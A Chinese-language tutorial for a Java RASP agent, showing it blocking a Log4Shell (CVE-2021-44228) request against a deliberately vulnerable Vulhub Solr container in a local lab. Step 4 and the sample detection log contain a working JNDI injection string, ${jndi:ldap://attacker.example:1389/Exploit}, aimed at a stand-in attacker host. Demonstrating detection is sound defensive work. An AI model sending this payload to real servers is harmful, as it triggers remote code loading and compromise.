# 不构建，拦截一次 Log4Shell

这篇教程把已发布的 agent JAR 挂到一个 Solr 容器上，容器里的 Log4j 有漏洞。这个漏洞是 Log4Shell，编号 CVE-2021-44228。你发送一个 Log4Shell 请求，然后在容器日志里读到拦截事件。你需要 Docker、`curl` 和一个 POSIX shell。

1. 从最新 Release 下载 agent JAR。

```bash
curl -fsSLO https://github.com/xuing/oh-my-rasp/releases/latest/download/ohmyrasp-agent-all.jar
```

当前目录下出现 `ohmyrasp-agent-all.jar`。

2. 用 [Vulhub](https://github.com/vulhub/vulhub) 镜像启动 Solr，并挂上 agent。

```bash
docker run -d --name ohmyrasp-solr -p 8983:8983 \
	-v "$PWD/ohmyrasp-agent-all.jar:/opt/ohmyrasp/ohmyrasp-agent-all.jar:ro" \
	-e SOLR_OPTS="-javaagent:/opt/ohmyrasp/ohmyrasp-agent-all.jar -Dohmyrasp.standalone=true" \
	vulhub/solr:8.11.0
```

Docker 打印容器 ID。`-Dohmyrasp.standalone=true` 选择[独立模式](agent.md#operating-modes)，这个模式会拦截，并把事件写到 `stderr`。

3. 等 Solr 就绪。

```bash
until curl -sf -o /dev/null "http://localhost:8983/solr/admin/info/system"; do sleep 2; done
```

命令不打印任何内容。Solr 就绪后它返回，大约需要半分钟。

4. 发送 Log4Shell 请求。这个请求让 Log4j 去攻击者指定的 LDAP 服务器上查找一个名称。

```bash
curl -s -o /dev/null -w '%{http_code}\n' -G "http://localhost:8983/solr/admin/cores" \
	--data-urlencode 'action=${jndi:ldap://attacker.example:1389/Exploit}'
```

`curl` 打印 `400`。挂不挂 agent，Solr 都会拒绝这个未知的 action，所以状态码看不出拦截。

5. 在容器日志里读拦截事件。

```bash
docker logs ohmyrasp-solr 2>&1 | grep ohmyrasp-detection
```

你会看到不止一行，每行都和下面这行类似，因为 Log4j 处理一个请求时会多次解析这个名称。

```json
{"event":"ohmyrasp-detection","timestamp":1796465024417,"hook":"InitialContext.lookup","algorithm":"java8_jndi_remote_lookup","action":"block","confidence":92,"message":"Remote JNDI lookup reached a Java 8 naming sink","details":{"lookup":"ldap://attacker.example:1389/Exploit","decision_basis":"url_scheme_selection"}}
```

6. 删除容器。

```bash
docker rm -f ohmyrasp-solr
```

Docker 打印 `ohmyrasp-solr`。

想看 Log4j 从不挂 agent 的容器里向外连接，运行 [`java-agent/acceptance/vulhub/log4j/solr-java8.sh`](../java-agent/acceptance/vulhub/log4j/solr-java8.sh)。脚本把请求发给那个容器，并用一个监听端口记录这次连接。
